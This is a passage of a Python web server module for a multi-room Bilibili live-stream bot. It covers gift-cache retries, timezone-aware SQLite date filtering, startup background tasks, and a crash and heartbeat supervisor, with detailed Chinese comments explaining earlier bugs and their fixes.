    global _GIFT_ICON_CACHE, _GIFT_NAME_CACHE, _GIFT_PRICE_CACHE, _GIFT_CACHE_BUILT, _GIFT_CACHE_RETRY_AT
    if _GIFT_CACHE_BUILT:
        return
    # 失败后不要把 `_GIFT_CACHE_BUILT` 永久置 True：以前启动时网络抖一下，
    # 礼物图标就整个进程生命周期都缺失（只能重启软件才恢复）。
    # 改成 5 分钟后再试一次，期间不发请求（避免每个请求都等 8 秒超时）。
    if time.time() < _GIFT_CACHE_RETRY_AT:
        return
    if not _GIFT_PRICE_CACHE:
        _GIFT_PRICE_CACHE = _load_gift_prices_from_disk()
    try:
        data = await asyncio.wait_for(live.get_gift_config(), timeout=8)
    except asyncio.TimeoutError:
        logger.warning("get_gift_config timed out (network issue), retry in %ds", _GIFT_CACHE_RETRY_SECONDS)
        _GIFT_CACHE_RETRY_AT = time.time() + _GIFT_CACHE_RETRY_SECONDS
        return
    except Exception as exc:
        logger.warning("get_gift_config failed: %s (retry in %ds)", exc, _GIFT_CACHE_RETRY_SECONDS)
        _GIFT_CACHE_RETRY_AT = time.time() + _GIFT_CACHE_RETRY_SECONDS
        return

    cache_id: dict[int, str] = {}
    cache_name: dict[str, str] = {}
    prices: dict[str, tuple[int, str]] = {}
    for g in data.get("list", []):
        gid = _safe_int(g.get("id"))
        name = g.get("name", "")
        icon = g.get("img_basic") or ""
        if name:
            # 价格与图标无关：免费/无图礼物也要能算金额
            prices[name] = (_safe_int(g.get("price")), str(g.get("coin_type") or "gold"))
        if not icon:
            continue
        if gid > 0:
            cache_id[gid] = icon
        if name:
            cache_name[name] = icon
    # **解析出来是空的就别碰已有缓存，也别把 `_GIFT_CACHE_BUILT` 置 True。**
    #
    # B站 的 `get_gift_config()` 在风控（-352）、灰度改版、返回 `{"code":-352}`
    # （没有 `list` 键）时一条都进不了循环。以前这里无条件：
    #     _GIFT_ICON_CACHE = cache_id      # 空 dict → 图标全丢
    #     _GIFT_CACHE_BUILT = True         # 永不重试 → 只能重启软件
    # 而价格表有 `if prices:` 保护 → 现象是「金额都对、图标全没」，很容易被当成
    # 前端问题。用户实际撞上它的方式就是「风控时段打开软件」。
    if not cache_id and not cache_name and not prices:
        _GIFT_CACHE_RETRY_AT = time.time() + _GIFT_CACHE_RETRY_SECONDS
        logger.warning(
            "get_gift_config 返回的礼物列表是空的（可能是风控/接口改版），"
            "保留已有礼物缓存，%ds 后重试", _GIFT_CACHE_RETRY_SECONDS)
        return
    if cache_id or cache_name:
        _GIFT_ICON_CACHE = cache_id
        _GIFT_NAME_CACHE = cache_name
    if prices:
        # **合并，不是替换**。以前是 `_GIFT_PRICE_CACHE = prices` 再整份存盘 ——
        # 接口这次没返回的老礼物（下架、改名、按分区过滤时只给一部分）
        # 就会从价格表里**永久消失**，而价格表是录播 XML 导入算金额的唯一依据：
        # 对应礼物在导入时金额算成 0，用户看到「导入了 N 条但金额是 0」。
        # 新返回的值优先（B站 调价要能生效），老条目保留。
        merged = dict(_GIFT_PRICE_CACHE or {})
        merged.update(prices)
        _GIFT_PRICE_CACHE = merged
        _save_gift_prices_to_disk(merged)
    _GIFT_CACHE_BUILT = True
    logger.info("gift cache built: %d by id, %d by name, %d prices",
                len(cache_id), len(cache_name), len(prices))


async def _ensure_gift_cache() -> None:
    if not _GIFT_CACHE_BUILT and time.time() >= _GIFT_CACHE_RETRY_AT:
        await _build_gift_cache()


async def _gift_cache_loop() -> None:
    """把礼物配置缓存**真的**重试到成功为止。

    以前启动时只有一个 `asyncio.create_task(_build_gift_cache())`，失败后
    `_build_gift_cache` 很体贴地把重试时间写进 `_GIFT_CACHE_RETRY_AT`
    （注释里还写着「改成 5 分钟后再试一次」）—— 但**没有任何地方读它**：
    `_ensure_gift_cache()` 只被遗留接口 `/api/user_gifts` 调用，而前端早就不调了。

    后果：启动那一次网络抖一下 / 撞上风控（`get_gift_config` 超时或空响应），
    礼物图标和价格表就**整个进程生命周期都缺失**，只能重启软件。用户看到的是
    「礼物都没图标」，而这和「机器人坏了」长得一模一样。

    这里用最朴素的方式兜住：没建成就按 `_GIFT_CACHE_RETRY_SECONDS` 重试，
    建成就退出（不再空转）。
    """
    while not _GIFT_CACHE_BUILT:
        # `_GIFT_CACHE_RETRY_SECONDS` 是模块级常量（测试可以压到 0.01 秒验证重试
        # 真的发生）；只夹一个下限防止有人把它写成 0 导致忙等。
        await asyncio.sleep(max(float(_GIFT_CACHE_RETRY_SECONDS), 0.01))
        if _GIFT_CACHE_BUILT:
            return
        try:
            await _build_gift_cache()
        except asyncio.CancelledError:
            raise
        except Exception as exc:  # noqa: BLE001
            logger.warning("礼物缓存重试失败：%s", exc)


# ══════════════════════════════════════════════════════════════════
#  DB
# ══════════════════════════════════════════════════════════════════

def _day_bounds(date_from: str = "", date_to: str = "",
                tz=None) -> tuple[int | None, int | None]:
    """`YYYY-MM-DD` → 配置时区的 [起, 止] 时间戳（闭区间，空串表示不限）。

    日期过滤统一走这个换算，而不是在 SQL 里写 `ayabot_date(ts) >= date(?)`：
    SQLite 调 Python 回调是逐行开销，20 万行要 0.6s，换成 ts 区间只走索引 6ms。
    日期格式不对时抛 ValueError（接口层转 400）。

    `tz` 是**这个房间自己的**时区（`_room_tz(room_id)`）。exe 下一个进程挂多个
    房间，只读进程全局时区会让窗口整体偏移 —— 实测跨月那几个小时查不到数据，
    用户看到的是「这个月统计是 0」。
    """
    lo = tzutil.day_range(date_from, tz)[0] if date_from else None
    hi = tzutil.day_range(date_to, tz)[1] if date_to else None
    return lo, hi


def _room_tz(room_id: str):
    """房间自己的时区（与 `_connect` / `StatsStore` 用同一份推导，带缓存）。"""
    try:
        return tzutil.tz_for_db_path(_room_db_path(room_id))
    except Exception:  # noqa: BLE001
        return None


#: 多选日期的上限（防止一长串 dates= 参数生成几千个 SQL OR 子句）。
_MAX_DATE_SELECTIONS = 400


def _parse_dates_param(dates: str, tz=None) -> list[tuple[int, int]] | None:
    """`dates=2026-06-01,2026-06-05` → 若干 ts 闭区间（None = 没指定）。

    **多选日期绝不能取 min/max**。只勾 1 号和 5 号时取 min/max 会连带处理
    中间没勾的日子 —— 对导出是多给了数据，对「清空弹幕」是删掉用户没选的。
    空串 / 全是非法日期 → None（调用方按「不限」处理，和以前一致）。
    """
    items = [x.strip() for x in str(dates or "").split(",") if x.strip()]
    if not items:
        return None
    # 上限：每个日期都会变成一个 `ts BETWEEN` 区间（不连续的选择不会合并），
    # 一个几千项的 URL 能生成几千个 OR 子句 —— SQLite 会拒绝或退化成全表扫。
    # 正常人最多勾一个月的日期，给 400 项足够宽。
    if len(items) > _MAX_DATE_SELECTIONS:
        raise tzutil.BadDateError(
            f"一次最多选择 {_MAX_DATE_SELECTIONS} 个日期（收到 {len(items)} 个）")
    return _dates_to_ranges(items, tz)


def _dates_to_ranges(dates: list[str], tz=None) -> list[tuple[int, int]] | None:
    """把一串 `YYYY-MM-DD` 合并成若干**连续**的 ts 闭区间。

    导出页支持多选日期（用户可以只勾 1 号和 5 号）。以前前端把选中的日期
    取 min/max 当成一个区间发给后端，于是「只选两天」会导出中间所有天
    —— 用户看到的数据比他要的多，而且完全没有提示。

    这里把日期排序后合并连续段：`[06-01, 06-02, 06-05]` → 两个区间。
    返回 None 表示这串日期里一个合法的都没有（调用方按「不限」处理）。
    用 ts 区间而不是 `ayabot_date(ts) IN (...)`：后者是逐行 Python 回调，
    20 万行要 0.6s，而 ts 区间能走索引。
    """
    import datetime as _dt

    parsed: list[tuple[_dt.date, int, int]] = []
    seen: set[_dt.date] = set()
    for raw in dates or []:
        text = str(raw or "").strip()
        if not text:
            continue
        try:
            lo, hi = _day_bounds(text, text, tz)
            day = _dt.date.fromisoformat(text[:10])
        except ValueError:
            continue          # 格式不对的日期跳过，不要整份导出失败
        if lo is None or hi is None or day in seen:
            continue
        seen.add(day)
        parsed.append((day, lo, hi))
    if not parsed:
        return None
    parsed.sort(key=lambda x: x[0])
    ranges: list[tuple[int, int]] = []
    cur_lo, cur_hi, cur_day = parsed[0][1], parsed[0][2], parsed[0][0]
    for day, lo, hi in parsed[1:]:
        if (day - cur_day).days == 1:
            cur_hi = hi
            cur_day = day
            continue
        ranges.append((cur_lo, cur_hi))
        cur_lo, cur_hi, cur_day = lo, hi, day
    ranges.append((cur_lo, cur_hi))
    return ranges


def _connect(db_path: str | Path) -> sqlite3.Connection:
    """统一建连接：注册按配置时区算日期/月份的 SQL 函数。

    少了这一步，SQL 里的 `ayabot_date(ts)` / `ayabot_month(ts)` 会直接报
    「no such function」，所以 server.py 里不要再直接 sqlite3.connect。
    """
    from app.storage import guard_db_path  # noqa: PLC0415

    guard_db_path(db_path)
    conn = sqlite3.connect(str(db_path))
    # 时区**钉在这个连接上**（取库所属房间的 config.yaml），不读进程全局：
    # 同一进程里另一个房间改了全局时区，这里的 ayabot_date()/ayabot_month()
    # 就会整体偏移，跨月那几个小时的数据在「按月统计」里查不到。
    tzutil.install_sqlite_functions(conn, tzutil.tz_for_db_path(db_path))
    return conn


def _get_db(allow_room_fallback: bool = True) -> sqlite3.Connection:
    """打开遗留的「全局 / 单房间」数据库（root config.yaml 的 storage.sqlite_path）。

    这 4 个接口（`/api/ranking`、`/api/user_gifts`、`/api/user_dates`、`/api/delete_old`）
    是单房间模式留下来的，多房间版本里前端已经全部改走 `/api/rooms/{id}/*`。
    但它们是**可达的 HTTP**，所以必须自己处理好三件事：

    1. **不能凭空造文件**：`sqlite3.connect()` 会顺手创建一个 0 字节的库，
       于是多房间部署里用户目录莫名多出一个 `data/bot.db`，接口再返回
       「no such table: gift_events」500 —— 和第 12 轮修的 `_room_db_path`
       是同一类坑，只是这里漏了。
    2. **多房间模式要能退化**：根库不存在时，只读接口退回第一个真正有数据的
       房间库（老用户从单房间升级上来，根库可能已经被搬进 rooms/ 里）。
    3. **破坏性接口不许猜**：`delete_old` 传 allow_room_fallback=False，
       根库不存在就直接报错，绝不能"猜一个房间"然后删它的数据。
    """
    path = Path(_DB_PATH)
    if not path.exists() or path.stat().st_size == 0:
        if allow_room_fallback:
            fallback = _first_room_db_path()
            if fallback is not None:
                path = fallback
    if not path.exists() or path.stat().st_size == 0:
        raise FileNotFoundError(
            f"没有可用的全局数据库（{_DB_PATH}）。多房间模式下请调用 /api/rooms/{{id}}/* 接口。"
        )
    conn = _connect(path)
    conn.row_factory = sqlite3.Row
    return conn


def _first_room_db_path() -> Optional[Path]:
    """第一个真正有数据的房间库（读遗留接口时的退化目标）。"""
    try:
        base = _base() / DEFAULT_ROOMS_DIR
        if not base.exists():
            return None
        for d in sorted(base.iterdir()):
            if not d.is_dir():
                continue
            p = _room_db_path(d.name)
            if p.exists() and p.stat().st_size > 0:
                return p
    except Exception as exc:  # noqa: BLE001
        logger.debug("find room db fallback failed: %s", exc)
    return None


def _parse_date(d: str) -> tuple[int, int]:
    """`YYYY-MM-DD` → 配置时区的当天 [起, 止) 时间戳。

    以前是 `datetime.strptime(...)` 后直接 `.timestamp()` —— 那是 **naive**
    datetime，`.timestamp()` 按**系统本地时区**解释。配置时区是 UTC、机器在东八区时，
    这里会整体偏 8 小时，「昨天/今天」的数据就查错窗口。
    统一走 `tzutil.day_range`（唯一时区来源），空串或格式错误抛 ValueError。
    """
    lo, _ = tzutil.day_range(d)
    _, hi = tzutil.day_range(d)
    return lo, hi + 1


def _safe_int(val: Any) -> int:
    """任意输入 → int，绝不抛。

    必须捕 `Exception` 而不是 `(ValueError, TypeError)`：JSON 里合法存在
    `Infinity` / `NaN`（`json.loads` 默认接受），`int(float('inf'))` 抛的是
    **OverflowError** —— 它从窄 except 里漏出去，一路冒到 `_list_rooms_from_disk`
    之类的循环里，让整个 `/api/rooms` 500（用户看到的是「后台打不开」）。
    `app/bot.py` 的同名函数早就是 `except Exception`，两处口径要一致。
    """
    try:
        return int(val)
    except Exception:  # noqa: BLE001
        return 0


# ══════════════════════════════════════════════════════════════════
#  Startup
# ══════════════════════════════════════════════════════════════════

@app.on_event("startup")
async def _startup():
    # 事件循环的异常处理器装在**这里**：同进程模式（exe）下所有房间机器人
    # 和 WebUI 共用 uvicorn 这一个循环，而循环只在 startup 之后才存在
    # （`init_app()` 是在没有循环的线程里调的，那里拿不到 loop）。
    # 默认处理器把「Task exception was never retrieved」写 stderr ——
    # 窗口模式下 stderr 是 devnull，fire-and-forget 任务炸掉就完全无声。
    from app.crashlog import install_loop_exception_handler  # noqa: PLC0415
    install_loop_exception_handler()
    # 后台加载礼物缓存，不阻塞启动。用**重试循环**而不是一次性任务：
    # 一次性任务失败后没有任何东西会再试，图标/价格表要等重启才恢复。
    asyncio.create_task(_gift_cache_loop())
    # 后台预热「检查更新」结果（用户打开页面时秒回）
    asyncio.create_task(_warm_update_cache())
    # 启动定期日志清理（后台线程，默认保留 3 天）
    start_periodic_log_cleanup()
    # 图片缓存也必须定期清：以前只在 init_app 里清一次，exe 用户开几周不重启，
    # 缓存目录只涨不清（一场热门直播能缓存上千张头像）。
    register_periodic_task(_clean_expired_cache, "image-cache")
    # 自动启动所有已配置的房间（Docker 部署时自动拉起）。
    # **one-shot**：它跑完就正常返回。不加标记的话 `_vital_guard_loop` 会把它
    # 当成「意外结束的长命任务」每 30 秒重建一次 —— 日志里会无限刷
    # 「auto-start: N rooms auto-started」，在测试/预览环境里
    # （`AYABOT_NO_AUTOSTART=1` 立刻返回）更会变成 30 秒一次的循环。
    _spawn_vital("auto_start", _auto_start_rooms, oneshot=True)
    # 房间守护：崩溃/假死自动恢复
    _spawn_vital("supervise", _supervise_loop)
    # 监管「监管者」：上面这个守护循环一旦意外结束，全房间的自动恢复就没了
    _spawn_vital("vital_guard", _vital_guard_loop)


#: 长命后台任务：名字 → 协程工厂。**必须能被重启**。
#: re-create 一次的成本极低，而它挂掉之后用户的感受是「机器人莫名其妙关了、
#: 点一下重启又好了」—— 那正是没人在监管的状态。
_VITAL_TASKS: dict[str, "asyncio.Task"] = {}
_VITAL_FACTORIES: dict[str, object] = {}
#: 一次性任务（跑完就结束是正常的）：guard 不许重建它们。
_VITAL_ONESHOT: set[str] = set()
#: 每个任务被重启的次数（写进日志，方便判断是不是反复在崩）
_VITAL_RESTARTS: dict[str, int] = {}


def _spawn_vital(name: str, factory, oneshot: bool = False) -> None:
    """创建/重建一个长命后台任务，并把异常打到日志里（不再静默）。

    `asyncio.create_task` 的异常**没人 retrieve 就等于消失在 devnull**：
    exe 是窗口模式，stderr 是空的。以前 `_supervise_loop` 一旦因为
    BaseException（或被别的任务连带取消）结束，房间守护就永久消失，
    而界面上一切正常 —— 用户只会说「机器人有时候自己就关了」。

    `factory` 必须是**可调用对象**（每次调用返回一个新协程）。传进来一个
    已经建好的协程对象是最容易犯的错：它只能 await 一次，被重建时就报
    `cannot reuse already awaited coroutine`，而 `_vital_guard_loop` 会每
    30 秒重试一次 —— 日志被刷满，任务永远起不来。这里直接拦住并关掉它。
    """
    if not callable(factory):
        # 协程对象既不能 call 也不能复用：关掉它（否则 Python 会警告
        # "coroutine was never awaited"），并明确报错到日志。
        if hasattr(factory, "close"):
            try:
                factory.close()  # type: ignore[union-attr]
            except Exception:  # noqa: BLE001
                pass
        logger.error(
            "后台任务 %s 的 factory 不是可调用对象（%s）—— 必须传函数，不能传已建好的协程",
            name, type(factory).__name__)
        return
    _VITAL_FACTORIES[name] = factory
    if oneshot:
        _VITAL_ONESHOT.add(name)
    try:
        coro = factory()
        if not inspect.isawaitable(coro):
            logger.error("后台任务 %s 的 factory 没有返回协程（返回了 %s）",
                         name, type(coro).__name__)
            return
        task = asyncio.create_task(coro, name=f"vital-{name}")
    except Exception as exc:  # noqa: BLE001
        logger.error("后台任务 %s 启动失败：%s", name, exc)
        return
    _VITAL_TASKS[name] = task

    def _done(t: "asyncio.Task", _name: str = name) -> None:
        if t.cancelled():
            logger.info("后台任务 %s 已取消（正常退出）", _name)
            return
        exc = t.exception()
        if exc is not None:
            logger.error("后台任务 %s 意外结束：%s", _name, exc, exc_info=exc)
        elif _name in _VITAL_ONESHOT:
            # 一次性任务跑完是正常的，别拿 WARNING 污染日志
            logger.info("后台任务 %s 已完成（一次性任务）", _name)
        else:
            logger.warning("后台任务 %s 提前结束（没有异常）", _name)

    task.add_done_callback(_done)


async def _vital_guard_loop() -> None:
    """每 30 秒确认长命后台任务还活着，死掉就重建。

    **这是「机器人意外关闭」的最后一道兜底**：`_supervise_loop` 负责重启房间，
    但要有人负责重启它。以前谁都没有 —— 守护循环一死，所有房间就再也不会
    自动恢复，而界面上仍然是「运行中 / 已停止」这种看不出问题的状态。
    """
    while True:
        await asyncio.sleep(30)
        for name, task in list(_VITAL_TASKS.items()):
            if name == "vital_guard" or name in _VITAL_ONESHOT:
                continue
            if not task.done():
                continue
            factory = _VITAL_FACTORIES.get(name)
            if factory is None:
                continue
            n = _VITAL_RESTARTS.get(name, 0) + 1
            _VITAL_RESTARTS[name] = n
            logger.warning("后台任务 %s 已结束，第 %d 次重建", name, n)
            _spawn_vital(name, factory)


@app.on_event("shutdown")
async def _shutdown():
    """关闭时停掉所有正在运行的房间 Bot。"""
    logger.info("WebUI shutting down, stopping all room bots...")
    try:
        rooms = _list_rooms_from_disk()
        for r in rooms:
            if r["status"] == "running":
                await stop_room_async(r["room_id"])
    except Exception as exc:
        logger.warning("shutdown cleanup failed: %s", exc)


async def _auto_start_rooms() -> None:
    """延迟扫描 rooms/ 目录，按上次状态自动启停房间 Bot。"""
    # 自检/预览/第三方工具可以设 `AYABOT_NO_AUTOSTART=1` 来彻底关掉「按真实状态
    # 管理房间」。为什么需要这个开关：自检脚本只要 `init_app()` 一次真实部署目录
    # 再起 uvicorn，`@app.on_event("startup")` 就会把这条后台逻辑拉起来 ——
    # 实测本机一次全量门禁把用户的真实机器人（真实凭证、真连 B站）拉起来跑了几分钟。
    # 把隔离做在「脚本记得改 base_dir」上不可靠（21 个脚本，漏一个就复发），
    # 所以给一个总闸：`run_all_checks.py` 对所有子进程设上它。
    if os.environ.get("AYABOT_NO_AUTOSTART") == "1":
        logger.info("auto-start: 跳过（AYABOT_NO_AUTOSTART=1，常见于自检/预览）")
        return
    try:
        await asyncio.sleep(3)
        cleanup_all_stale_pidfiles()
        saved = _load_room_states()
        desired = _load_desired_states()   # 一定是 dict（见 _load_room_states 的说明）
        rooms = _list_rooms_from_disk()
        if not rooms:
            logger.info("auto-start: no rooms found on disk")
            return
        started = 0
        kept = 0
        for room in rooms:
            room_id = room["room_id"]
            should_run = desired.get(room_id, saved.get(room_id, False))
            status = room_status(room_id)
            if should_run and status != "running":
                logger.info("auto-start: starting room %s (was running before restart)", room_id)
                ok = await start_room_async(room_id)
                if ok:
                    started += 1
                else:
                    logger.warning("auto-start: room %s failed to start", room_id)
            elif not should_run and status == "running":
                # **绝不在启动时停掉一个正在跑的房间。**
                #
                # 这里以前是 `await stop_room_async(room_id)`。危险在于
                # 「desired 说 false」并不等于「用户要它停」：
                #   - `desired_states.json` 可能没写成功（历史上 `_save_desired_states`
                #     静默失败过），于是用户在界面上启动了，磁盘上还是 false；
                #   - 同一份部署目录上可能出现第二个 WebUI（预览站、`start.bat`、
                #     自检脚本 `init_app(真实 config)`、升级时旧版本还没退），
                #     它读到的 desired 是旧值 → 启动 3 秒后把**另一个进程**正在跑的
                #     机器人 `taskkill /T` 掉；
                #   - 用户手改过 desired_states.json（想临时关掉某个房间）。
                # 这几种情况下，杀一个健康的机器人都是净损失：用户看到的是
                # 「机器人自己关了」，点一下重启又好了（用户原话）。
                #
                # 停房间只能由**用户显式点击**（`/api/rooms/{id}/stop`）或
                # `_supervise_loop` 按崩溃策略决定。启动阶段一律按「只做加法」处理。
                kept += 1
                logger.warning(
                    "auto-start: room %s 正在运行但期望状态是「不运行」，"
                    "按「只做加法」原则保持运行（要停请点停止）。"
                    "若这不是你的操作，说明有另一个 WebUI 实例在读同一份 desired_states.json",
                    room_id)
            else:
                logger.debug("auto-start: room %s status unchanged, skip", room_id)
        logger.info("auto-start: %d rooms auto-started, %d kept running (desired=false)",
                    started, kept)
        # 保存启动后的状态
        _save_room_states()
    except Exception as exc:
        logger.error("auto-start: error: %s", exc, exc_info=True)


# ══════════════════════════════════════════════════════════════════
#  房间守护：崩溃/假死自动恢复
# ══════════════════════════════════════════════════════════════════

_SUPERVISE_INTERVAL = 20.0          # 巡检间隔（秒）
_HEARTBEAT_STALE_SECONDS = 180      # 心跳超过该时长视为假死
_CRASH_WINDOW = 900.0               # 崩溃统计窗口（15 分钟）
_CRASH_MAX_ATTEMPTS = 5             # 窗口内最多自动重启次数
_CRASH_COOLDOWN = 600.0             # 超过次数后冷却 10 分钟

_restart_attempts: dict[str, list[float]] = {}
_zombie_restarts: dict[str, float] = {}
_no_heartbeat_since: dict[str, float] = {}
_NO_HEARTBEAT_GRACE = 120.0        # 状态 running 但从未写过心跳，宽限这么久


def _crash_info_path(room_id: str) -> Path:
    return _room_data_file(room_id, "crash_info.json")


def _bot_error_path(room_id: str) -> Path:
    """同进程 Bot 崩溃时写的详细错误（异常 + traceback 尾部）。

    和 crash_info.json 分开存：
    - crash_info 由守护进程写「它观察到的现象」（进程已退出 / 心跳超时）
    - bot_error 由 Bot 自己写「它为什么退出」（异常类型 + 堆栈）
    守护进程重启时把两者拼起来给用户看，否则用户只看到「进程已退出」，
    完全不知道是代码 bug、网络问题还是被系统杀了。
    """
    return _room_data_file(room_id, "bot_error.json")


def _write_crash_info(room_id: str, reason: str, exit_code: Optional[int] = None,
                      paused: bool = False, retry_at: float = 0.0) -> None:
    try:
        path = _crash_info_path(room_id)
        path.parent.mkdir(parents=True, exist_ok=True)
        payload = {
            "ts": int(time.time()),
            # 这个文件也会显示在房间卡片上（用户会截图），
            # 而 reason 可能是「进程已退出：<异常消息>」，异常里可能带 URL。
            "reason": redact_text(reason, limit=400),
            "exit_code": exit_code,
            "attempts": len(_restart_attempts.get(room_id, [])),
            # paused=True 表示守护进程已放弃自动重启（连续崩溃太频繁），
            # retry_at 是下次还会再试的时间。前端据此改文案，不要再说「已自动重启」。
            "paused": bool(paused),
            "retry_at": int(retry_at or 0),
        }
        atomic_write_text(path, json.dumps(payload, ensure_ascii=False))
    except Exception as exc:  # noqa: BLE001
        logger.debug("write crash info failed: %s", exc)


def _take_bot_error(room_id: str) -> str:
    """取走同进程 Bot 的崩溃详情（读后删除，避免下次复用到旧错误）。"""
    try:
        path = _bot_error_path(room_id)
        if not path.exists():
            return ""
        data = json.loads(path.read_text(encoding="utf-8"))
        path.unlink(missing_ok=True)
        if isinstance(data, dict):
            return str(data.get("reason") or "")
    except Exception as exc:  # noqa: BLE001
        logger.debug("read bot error failed: %s", exc)
    return ""


def _clear_crash_state(room_id: str) -> None:
    """手动启动/重启后清掉崩溃记录、崩溃详情和限流计数。

    不清限流计数的话，用户点完重启、下一次崩溃会立刻又被判「连续崩溃」而暂停重启，
    看起来就像「重启不生效」。
    """
    for path in (_crash_info_path(room_id), _bot_error_path(room_id)):
        try:
            path.unlink(missing_ok=True)
        except Exception:  # noqa: BLE001
            pass
    _restart_attempts.pop(room_id, None)
    _zombie_restarts.pop(room_id, None)
    _no_heartbeat_since.pop(room_id, None)


def _read_crash_info(room_id: str) -> dict:
    """读崩溃详情。返回值也过 `_json_safe`：它是 `/api/rooms` 响应的一部分，
    里面的 `Infinity`/`NaN` 会让整个房间列表 500（见 `_json_safe`）。"""
    try:
        path = _crash_info_path(room_id)
        if path.exists():
            data = json.loads(path.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return _json_safe(data)
    except Exception:  # noqa: BLE001
        pass
    return {}


def _restart_allowed(room_id: str, now: float) -> bool:
    """崩溃重启限流：窗口内最多 5 次，超限后冷却。"""
    history = [t for t in _restart_attempts.get(room_id, []) if now - t < _CRASH_WINDOW]
    _restart_attempts[room_id] = history
    if len(history) < _CRASH_MAX_ATTEMPTS:
        return True
    return (now - history[-1]) > _CRASH_COOLDOWN


async def _recover_room(room_id: str, reason: str, now: float) -> None:
    # 同进程 Bot 自己写的崩溃详情优先（比「进程已退出」有用得多）
    detail = _take_bot_error(room_id)
    if detail:
        reason = f"{reason}：{detail}"[:300]
    if not _restart_allowed(room_id, now):
        # 连续崩溃太频繁 → 暂停自动重启。**这里必须写 crash_info**：
        # 以前只打一行日志就 return，房间就那样死着，前端什么提示都没有，
        # 用户看到的就是「机器人意外关闭，得手动点重启」。
        history = _restart_attempts.get(room_id, [])
        retry_at = (history[-1] + _CRASH_COOLDOWN) if history else (now + _CRASH_COOLDOWN)
        _write_crash_info(
            room_id,
            f"{reason}（连续 {len(history)} 次崩溃，已暂停自动重启）",
            last_exit_code(room_id), paused=True, retry_at=retry_at)
        logger.warning(
            "supervisor: room %s crashed too often (%d times/15min), 冷却中，暂停自动重启（%s 后重试）",
            room_id, len(history), time.strftime("%H:%M:%S", time.localtime(retry_at)),
        )
        return
    _restart_attempts.setdefault(room_id, []).append(now)
    exit_code = last_exit_code(room_id)
    _write_crash_info(room_id, reason, exit_code)
    logger.warning(
        "supervisor: room %s %s (exit_code=%s) — 自动重启 (第 %d 次)",
        room_id, reason, exit_code, len(_restart_attempts[room_id]),
    )
    try:
        ok = await restart_room_async(room_id)
        if not ok:
            # 自动重启失败**必须落到界面上**。以前这里只打一行日志：
            # 用户看到的是「进程已退出」+ 崩溃次数一直涨，然后 15 分钟后变成
            # 「已暂停自动重启」—— 从头到尾不知道到底是配置写错了、
            # 依赖缺失还是端口被占。重启失败的原因是确定性的（不是网络抖动），
            # 所以把最新一次 bot_error 写进 crash_info，让它一直显示。
            detail = _take_bot_error(room_id)
            why = f"（自动重启失败：{detail}）" if detail else "（自动重启失败）"
            _write_crash_info(room_id, f"{reason}{why}"[:300], exit_code)
            logger.error("supervisor: room %s restart failed: %s", room_id, detail or "-")
    except Exception as exc:  # noqa: BLE001
        _write_crash_info(room_id, f"{reason}（自动重启异常：{exc}）"[:300], exit_code)
        logger.error("supervisor: room %s restart error: %s", room_id, exc, exc_info=True)


def _room_waiting_login(room_id: str) -> bool:
    """当前**正在运行的这个进程**是不是在等扫码登录。

    等扫码不是故障，重启解决不了（新进程还是等），但它的特征和僵尸任务一模一样：
    进程活着、`bot_status.json` 里没有 ts。以前守护进程因此把它当僵尸，
    每 10 分钟重启一次并写一条「疑似僵尸任务」的崩溃横幅 —— 用户看到的是
    「机器人莫名其妙关了又自己起来」，真正原因其实是「等你扫码」。

    pid 必须对得上：状态文件可能是上一次运行留下的，那时重启是**有用**的
    （新进程会重新读凭证文件，用户如果已经扫过码就直接恢复）。
    """
    st = _read_room_json(room_id, "auth_status.json") or {}
    if str(st.get("status") or "") != "needs_login":
        return False
    try:
        status_pid = int(st.get("pid") or 0)
    except (TypeError, ValueError, OverflowError):
        # OverflowError：`auth_status.json` 里写着 `Infinity`（json.loads 接受）
        # 时 `int(float('inf'))` 抛的不是 ValueError。漏掉它 → 这个函数抛异常 →
        # `_supervise_once` 里那间房的每一次巡检都以「check error」结束，
        # 于是**永远不重启也不会写崩溃横幅** = 用户看到「机器人莫名其妙关了」。
        return False
    if status_pid <= 0:
        return False
    try:
        from app.process_manager import _inproc_is_running, _read_pid  # noqa: PLC0415
        running_pid = _read_pid(room_id)
        if _inproc_is_running(room_id):
            # 同进程模式（exe）：pid 就是 WebUI 自己的 pid
            running_pid = os.getpid()
    except Exception:  # noqa: BLE001
        return False
    return bool(running_pid) and int(running_pid) == status_pid


async def _supervise_once() -> None:
    desired = _load_desired_states()   # 一定是 dict（见 _load_room_states 的说明）
    if not desired:
        return
    rooms = {r["room_id"] for r in _list_rooms_from_disk()}
    now = time.time()
    for room_id, should_run in desired.items():
        if not should_run or room_id not in rooms:
            continue
        try:
            if room_status(room_id) != "running":
                # 用户主动点「停止」会把 desired 置 false，所以这里只可能是崩溃
                await _recover_room(room_id, "进程已退出", now)
                continue

            # 等扫码登录不是故障：跳过，别重启、别写崩溃横幅
            if _room_waiting_login(room_id):
                _no_heartbeat_since.pop(room_id, None)
                continue

            heartbeat = _read_room_json(room_id, "bot_status.json")
            ts = int(heartbeat.get("ts") or 0)
            if not ts:
                # 状态 running 但从未写过心跳：僵尸 Task（事件循环已关）或卡在启动。
                # 旧版这里直接 continue，于是这类房间永远「看起来在跑、实际全废」。
                first_seen = _no_heartbeat_since.setdefault(room_id, now)
                if now - first_seen <= _NO_HEARTBEAT_GRACE:
                    continue
                await _zombie_restart_async(
                    room_id, f"运行中但 {int(now - first_seen)}s 没有心跳（疑似僵尸任务）", now)
                continue
            _no_heartbeat_since.pop(room_id, None)
            stale = now - ts
            if stale <= _HEARTBEAT_STALE_SECONDS:
                continue
            # 进程还在但心跳停了：卡死 / 事件循环阻塞 / 连接僵死
            await _zombie_restart_async(
                room_id, f"心跳超时 {int(stale)}s（疑似卡死）", now)
        except Exception as exc:  # noqa: BLE001
            logger.error("supervisor: room %s check error: %s", room_id, exc, exc_info=True)


async def _zombie_restart_async(room_id: str, reason: str, now: float) -> None:
    """「进程活着但不动了」的重启 —— **必须和崩溃走同一本账**。

    以前这两条分支（心跳超时 / 从没写过心跳）自己写一行 crash_info 就直接
    `restart_room_async()`：既不记入 `_restart_attempts`，也永远不写
    `paused=True`。于是：

      - 一个修不好的房间（每次启动都在同一处卡死）被**每 10 分钟重启一次，
        永远停不下来**，界面每次都说「守护进程已自动重启」；
      - `crash_info.attempts` 一直是 0，用户连「第几次」都看不到。

    用户看到的就是「机器人莫名其妙关了又自己起来，一直这样」。
    现在统一走 `_recover_room`，超过 `_CRASH_MAX_ATTEMPTS` 会和其他崩溃一样
    被暂停并明确告知。
    """
    # 同一次卡死只处理一次：重启后旧心跳文件还在（ts 仍是老的），
    # 下一轮巡检会立刻又判定「心跳超时」→ 不设冷却就会 20 秒一次无限重启。
